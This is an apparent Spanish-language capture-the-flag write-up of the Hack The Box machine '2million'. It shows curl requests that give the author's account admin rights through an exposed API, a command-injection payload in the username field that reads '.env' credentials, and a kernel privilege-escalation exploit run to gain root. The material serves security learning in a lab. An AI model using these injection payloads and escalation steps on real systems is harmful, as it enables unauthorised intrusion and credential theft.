
### Escaneo de Puertos con Nmap

Antes de comenzar cualquier ataque, es fundamental realizar una fase de **reconocimiento**. En este caso, comenzamos con un escaneo de puertos contra la **máquina objetivo** con el fin de identificar servicios expuestos que podamos aprovechar para obtener acceso.

```java
nmap -p- --open -Pn -n -T5 -sSVC -vvv <IP>
````

<img src="/budahacksecurity/uploads/md_images/two/tw7.png" style="max-width:100%; border-radius:8px;">

Obtenemos **dos puertos abiertos** en la máquina objetivo. Al analizar el **puerto 80 (HTTP)**, observamos que está asociado a un **nombre de dominio personalizado**. Para acceder correctamente a este sitio desde nuestro navegador, debemos agregar el dominio a nuestro archivo `/etc/hosts`.

Para hacerlo, editamos el archivo con privilegios de superusuario:

```bash
sudo nano /etc/hosts
```



### Enumeración del Puerto 80 (HTTP)

Al acceder al sitio web a través del **puerto 80**, se nos presenta una versión antigua del sitio web oficial de **Hack The Box**. Durante la enumeración, notamos que al hacer clic en el botón **“Join”** el navegador redirige a un **directorio de invitación**.

Al revisar el **código fuente de la página**, encontramos una referencia directa a este directorio, lo que sugiere que podría ser un punto de entrada útil para continuar la explotación u obtener una invitación.

<img src="/budahacksecurity/uploads/md_images/two/tw1.png" style="max-width:100%; border-radius:8px;">

<img src="/budahacksecurity/uploads/md_images/two/tw8.png" style="max-width:100%; border-radius:8px;">

Una vez dentro del directorio **`/invite`**, el sitio solicita un **código de invitación** para continuar. Sin embargo, al inspeccionar los elementos usando las herramientas de desarrollador del navegador (por ejemplo, presionando F12), notamos algo interesante:

Al recargar la página, se carga un archivo JavaScript llamado:

```javascript
inviteapi.min.js
```

<img src="/budahacksecurity/uploads/md_images/two/tw2.png" style="max-width:100%; border-radius:8px;">

---

### Desofuscando el Código

```javascript
function verifyInviteCode(code) {
    var formData = { "code": code };
    $.ajax({
        type: "POST",
        dataType: "json",
        data: formData,
        url: '/api/v1/invite/verify',
        success: function(response) {
            console.log(response)
        },
        error: function(response) {
            console.log(response)
        }
    });
}

function makeInviteCode() {
    $.ajax({
        type: "POST",
        dataType: "json",
        url: '/api/v1/invite/how/to/generate',
        success: function(response) {
            console.log(response)
        },
        error: function(response) {
            console.log(response)
        }
    });
}
```

Como resultado de analizar el código JavaScript desofuscado, identificamos dos funciones clave:

* **`verifyInviteCode(code)`**: Verifica si un código de invitación es válido.
* **`makeInviteCode()`**: Genera un nuevo código de invitación contactando el endpoint:

```javascript
/api/v1/invite/how/to/generate
```

Usando esta información, podemos **interceptar directamente la solicitud** que hace el navegador utilizando herramientas como `curl`, lo que nos permite obtener un código de invitación **sin usar la interfaz web**.

```ruby
curl -s -X POST http://2million.htb/api/v1/invite/how/to/generate 
```

Al realizar la solicitud a la API, recibimos una respuesta que está **codificada en ROT13**, un cifrado de sustitución simple que desplaza cada letra 13 posiciones en el alfabeto.

Esto significa que, para entender el mensaje, debemos **decodificarlo usando ROT13**, lo cual revelará el contenido real y las instrucciones.

```ruby
{
  "0": 200,
  "success": 1,
  "data": {
    "data": "Va beqre gb trarengr gur vaivgr pbqr, znxr n CBFG erdhrfg gb /ncv/i1/vaivgr/trarengr",
    "enctype": "ROT13"
  },
  "hint": "Data is encrypted ... We should probbably check the encryption type in order to decrypt it..."
}
```

Para interpretar el mensaje codificado en ROT13 devuelto por la API, usamos la herramienta en línea **CyberChef**.

Pasos realizados:

1. Copiar el texto cifrado del campo `data`.
2. Pegarlo en la interfaz de CyberChef.
3. Aplicar la operación **ROT13**.
4. Obtener el mensaje decodificado en texto plano, que proporciona las instrucciones para el siguiente paso.

<img src="/budahacksecurity/uploads/md_images/two/tw3.png" style="max-width:100%; border-radius:8px;">

El mensaje decodificado indica que, para generar el código de invitación, debemos enviar una solicitud **POST** al siguiente endpoint:

```javascript
/api/v1/invite/generate
```

Procedemos a usar `curl` nuevamente para enviar la solicitud **POST** al endpoint indicado y recuperar el código de invitación.

```ruby
curl -s -X POST http://2million.htb/api/v1/invite/generate
```

Al enviar la solicitud, recibimos una respuesta que contiene un código **codificado en Base64**. Este formato se usa comúnmente para transmitir de forma segura datos binarios o texto codificado a través de canales basados en ASCII.

Para continuar, debemos **decodificar esta cadena Base64** para obtener el código de invitación real.

```ruby
{"0":200,
"success":1,
"data":{"code":"NTZMOVItNjhWUk4tNlNMQ00tNFRXTVM=","format":"encoded"}}%  
```

Lo decodificamos de la siguiente manera:

```ruby
echo -n "NTZMOVItNjhWUk4tNlNMQ00tNFRXTVM=" | base64 --decode
```

Después de decodificarlo, finalmente obtenemos el código de invitación:

```ruby
56L9R-68VRN-6SLCM-4TWMS
```

Una vez que tenemos el código de invitación, somos redirigidos a la página de registro. Usamos el código para completar el formulario de registro y crear una cuenta.

Tras registrarnos exitosamente, obtenemos acceso completo a la plataforma de Hack The Box y podemos continuar con la exploración y el pentesting.

<img src="/budahacksecurity/uploads/md_images/two/tw4.png" style="max-width:100%; border-radius:8px;">

<img src="/budahacksecurity/uploads/md_images/two/tw9.png" style="max-width:100%; border-radius:8px;">

---

### 2. Explotación

Al revisar nuevamente el código fuente de la página, encontramos otra ruta que apunta a una API:

<img src="/budahacksecurity/uploads/md_images/two/tw5.png" style="max-width:100%; border-radius:8px;">

Procedemos a enviar una solicitud a la API usando Burp Suite:

<img src="/budahacksecurity/uploads/md_images/two/tw10.png" style="max-width:100%; border-radius:8px;">

En la solicitud analizada, observamos varias rutas que hacen referencia a **Admin**. Esto llama nuestra atención, ya que podrían estar relacionadas con funcionalidad administrativa. Revisamos manualmente cada una de estas rutas para ver si alguna está expuesta o permite el acceso sin autenticación especial. Esto puede ayudarnos a identificar puntos débiles o funcionalidad oculta en la aplicación.

```ruby
curl "http://2million.htb/api/v1/admin/settings/update" -X PUT --header "Cookie: PHPSESSID=ke4qc3tgdq9rremt6jou3gi3ia;" --header "Content-Type: application/json"
```

<img src="/budahacksecurity/uploads/md_images/two/tw11.png" style="max-width:100%; border-radius:8px;">

Una vez que agregamos correctamente el header `Content-Type` a la solicitud, vemos que la respuesta devuelve un parámetro llamado `email`. Esto indica que la API está procesando los datos enviados y probablemente espera un valor relacionado con un correo electrónico.

Enviamos la solicitud nuevamente:

```ruby
curl "http://2million.htb/api/v1/admin/settings/update" -X PUT --header "Cookie: PHPSESSID=ke4qc3tgdq9rremt6jou3gi3ia;" --header "Content-Type: application/json" --data '{"email": "prueba@prueba.com", "admin": "1" }'
```

<img src="/budahacksecurity/uploads/md_images/two/tw6.png" style="max-width:100%; border-radius:8px;">

Agregamos el parámetro `is_admin` a la solicitud:

```ruby
curl "http://2million.htb/api/v1/admin/settings/update" -X PUT --header "Cookie: PHPSESSID=ke4qc3tgdq9rremt6jou3gi3ia;" --header "Content-Type: application/json" --data '{"email": "buda@2million.htb", "is_admin": 1}'
```

```ruby
{"id":18,"username":"buda","is_admin":1}
```

<img src="/budahacksecurity/uploads/md_images/two/tw12.png" style="max-width:100%; border-radius:8px;">

A continuación, inspeccionamos la ruta relacionada con la funcionalidad de VPN. Confirmamos que se genera un archivo de configuración. Sin embargo, al modificar el parámetro `username` y establecer su valor como `";ls;"`, descubrimos que es posible ejecutar comandos arbitrarios en el servidor.

Esto confirma la presencia de una **vulnerabilidad de inyección de comandos**, que nos permite interactuar directamente con el sistema a través de la API.

```ruby
curl "http://2million.htb/api/v1/admin/vpn/generate" -X POST --header "Cookie: PHPSESSID=ke4qc3tgdq9rremt6jou3gi3ia;" --header "Content-Type: application/json" --data "{\"username\":\";ls;\"}"
```

<img src="/budahacksecurity/uploads/md_images/two/tw13.png" style="max-width:100%; border-radius:8px;">

Ahora que podemos ejecutar comandos arbitrarios en el servidor, aprovechamos esta capacidad para inspeccionar el archivo `database.php`, con el objetivo de localizar credenciales de la base de datos u otra información sensible que nos permita avanzar más.

```ruby
curl "http://2million.htb/api/v1/admin/vpn/generate" -X POST --header "Cookie: PHPSESSID=ke4qc3tgdq9rremt6jou3gi3ia;" --header "Content-Type: application/json" --data "{\"username\":\";cat Database.php;\"}"  
```

```ruby
<?php

class Database 
{
    private $host;
    private $user;
    private $pass;
    private $dbName;

    private static $database = null;
    
    private $mysql;

    public function __construct($host, $user, $pass, $dbName)
    {
        $this->host     = $host;
        $this->user     = $user;
        $this->pass     = $pass;
        $this->dbName   = $dbName;

        self::$database = $this;
    }

    public static function getDatabase(): Database
    {
        return self::$database;
    }

    public function connect()
    {
        $this->mysql = new mysqli($this->host, $this->user, $this->pass, $this->dbName);
    }

    public function query($query, $params = [], $return = true)
    {
        $types = "";
        $finalParams = [];

        foreach ($params as $key => $value)
        {
            $types .= str_repeat($key, count($value));
            $finalParams = array_merge($finalParams, $value);
        }

        $stmt = $this->mysql->prepare($query);
        $stmt->bind_param($types, ...$finalParams);

        if (!$stmt->execute())
        {
            return false;
        }

        if (!$return)
        {
            return true;
        }

        return $stmt->get_result() ?? false;
    }
}%                       
```

Dado que no encontramos credenciales directamente en el archivo `database.php`, decidimos listar los archivos ocultos del sistema. Al hacerlo, descubrimos un archivo llamado `.env`.

```ruby
curl "http://2million.htb/api/v1/admin/vpn/generate" -X POST --header "Cookie: PHPSESSID=ke4qc3tgdq9rremt6jou3gi3ia;" --header "Content-Type: application/json" --data "{\"username\":\";ls -la;\"}"  
```

<img src="/budahacksecurity/uploads/md_images/two/tw14.png" style="max-width:100%; border-radius:8px;">

Abrimos el archivo oculto `.env` y confirmamos que contiene el usuario y la contraseña. Usando estas credenciales, iniciamos sesión vía SSH en la máquina y obtenemos exitosamente la primera flag.

```ruby
curl "http://2million.htb/api/v1/admin/vpn/generate" -X POST --header "Cookie: PHPSESSID=ke4qc3tgdq9rremt6jou3gi3ia;" --header "Content-Type: application/json" --data "{\"username\":\";cat .env;\"}" 
```

<img src="/budahacksecurity/uploads/md_images/two/tw15.png" style="max-width:100%; border-radius:8px;">

```ruby
user = admin
pass = SuperDuperPass123
```

<img src="/budahacksecurity/uploads/md_images/two/tw16.png" style="max-width:100%; border-radius:8px;">

Después de enumerar el sistema, encontramos un correo del administrador que menciona una vulnerabilidad del kernel de Linux llamada **OverlayFS / FUSE**. Investigamos más a fondo y encontramos la siguiente referencia del exploit:

[https://github.com/puckiestyle/CVE-2023-0386](https://github.com/puckiestyle/CVE-2023-0386)

**El exploit ya está descargado en la máquina. Procedemos con los siguientes pasos:**

1. Abrir **dos terminales** como el usuario `admin`.
2. En la **primera terminal**, ejecutar:

```ruby
./fuse ./ovlcap/lower ./gc   
```

En la **segunda terminal**, ejecutar:

```ruby
./exp
```

<img src="/budahacksecurity/uploads/md_images/two/tw17.png" style="max-width:100%; border-radius:8px;">

Si el exploit se ejecuta correctamente, obtenemos **acceso root**.

---

### Conclusión

Aunque la máquina está clasificada como *easy*, me permitió desarrollar y reforzar habilidades importantes, especialmente en **enumeración de servicios** y el **uso de herramientas como `curl`** para interactuar directamente con APIs del lado del servidor. Fue una experiencia muy interesante y educativa que ayudó a mejorar mi enfoque analítico y a profundizar mi comprensión de la lógica detrás de la explotación local y remota.


